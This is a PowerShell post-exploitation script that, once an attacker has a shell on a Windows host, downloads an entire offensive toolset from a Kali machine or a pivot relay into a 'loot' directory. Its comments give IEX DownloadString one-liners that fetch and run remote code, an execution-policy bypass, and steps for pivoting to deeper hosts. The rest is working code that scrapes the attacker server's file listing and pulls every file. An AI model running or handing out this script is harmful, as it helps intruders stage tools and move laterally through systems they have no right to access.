# grab.ps1  -  pull the ENTIRE windows toolset from Kali (or from a foothold relay) in one shot.
# Run this the moment you land a shell instead of downloading each tool by hand.
#
# --- From Kali (first machine) ---
#   IEX(New-Object Net.WebClient).DownloadString('http://KALI/windows/grab.ps1') ; Grab -KaliIP KALI
#   powershell -ep bypass -f grab.ps1 -KaliIP 192.168.56.102 -Dest C:\Temp
#
# --- Relay to a DEEPER host that can't reach Kali (pivot) ---
#   1. On machine 1 (already grabbed):   cd C:\Windows\Temp\loot ;  .\httpsrv.exe 80
#   2. On machine 2:  IEX(New-Object Net.WebClient).DownloadString('http://HOST1/grab.ps1') ; Grab -KaliIP HOST1
#      (grab auto-detects httpsrv's flat layout -- SAME command, just point it at machine 1)
#
# Serve from Kali with (per SharePoint/README.md):   cd TOOLSET/SharePoint && python3 -m http.server 80
param(
  [Parameter(Mandatory=$true)][string]$KaliIP,
  [int]$Port = 80,
  [string]$Dest = "$env:TEMP\loot",
  [string]$Base = ""        # optional override, e.g. "/windows/" (Kali) or "/" (httpsrv relay). Blank = auto.
)

function Grab {
  param([string]$KaliIP, [int]$Port = 80, [string]$Dest = "$env:TEMP\loot", [string]$Base = "")
  $root = "http://${KaliIP}:$Port"

  # Which URL path holds the file listing?  Kali serves it under /windows/ ; httpsrv (relay) serves
  # a flat directory at / .  If the caller didn't force one with -Base, try both, in that order.
  $cands = if ($Base) { @($Base) } else { @('/windows/', '/') }

  $listUrl = $null; $links = $null
  foreach ($c in $cands) {
    $u = "$root$c"
    try { $page = Invoke-WebRequest -Uri $u -UseBasicParsing -TimeoutSec 10 } catch { continue }

    # Pull hrefs out of the listing (works for python http.server AND httpsrv).
    $hrefs = @()
    if ($page.Links) { $hrefs = $page.Links | ForEach-Object { $_.href } }
    if (-not $hrefs) { $hrefs = [regex]::Matches($page.Content, 'href="([^"]+)"') | ForEach-Object { $_.Groups[1].Value } }

    $l = $hrefs |
         Where-Object { $_ } |
         ForEach-Object { $_ -replace '^/', '' } |                         # httpsrv emits "/name" -> "name"
         Where-Object { $_ -and $_ -notmatch '^(\.\.|https?:|\?|#)' -and $_ -notmatch '/$' } |
         Select-Object -Unique
    if ($l) { $listUrl = $u; $links = $l; break }
  }

  if (-not $links) { Write-Host "[-] could not get a file list from $root (tried: $($cands -join ', '))"; return }

  New-Item -ItemType Directory -Force -Path $Dest | Out-Null
  Write-Host "[*] pulling $listUrl -> $Dest"
  foreach ($f in $links) {
    $url = "$listUrl$f"
    $out = Join-Path $Dest $f
    try {
      Invoke-WebRequest -Uri $url -OutFile $out -UseBasicParsing -TimeoutSec 30
      Write-Host "  + $f"
    } catch {
      Write-Host "  ! failed: $f ($_)"
    }
  }
  $n = (Get-ChildItem $Dest -File -ErrorAction SilentlyContinue).Count
  Write-Host "[+] done -- $n files in $Dest"
  Get-ChildItem $Dest -File -ErrorAction SilentlyContinue | Sort-Object Name | ForEach-Object { Write-Host "  $($_.Name)" }
}

# When dot-sourced/IEX'd this just DEFINES Grab (call it yourself). Only auto-run when launched as a
# script file with -KaliIP actually supplied (so the IEX bootstrap doesn't fire a blank run).
if ($MyInvocation.InvocationName -ne '.' -and $KaliIP) { Grab -KaliIP $KaliIP -Port $Port -Dest $Dest -Base $Base }
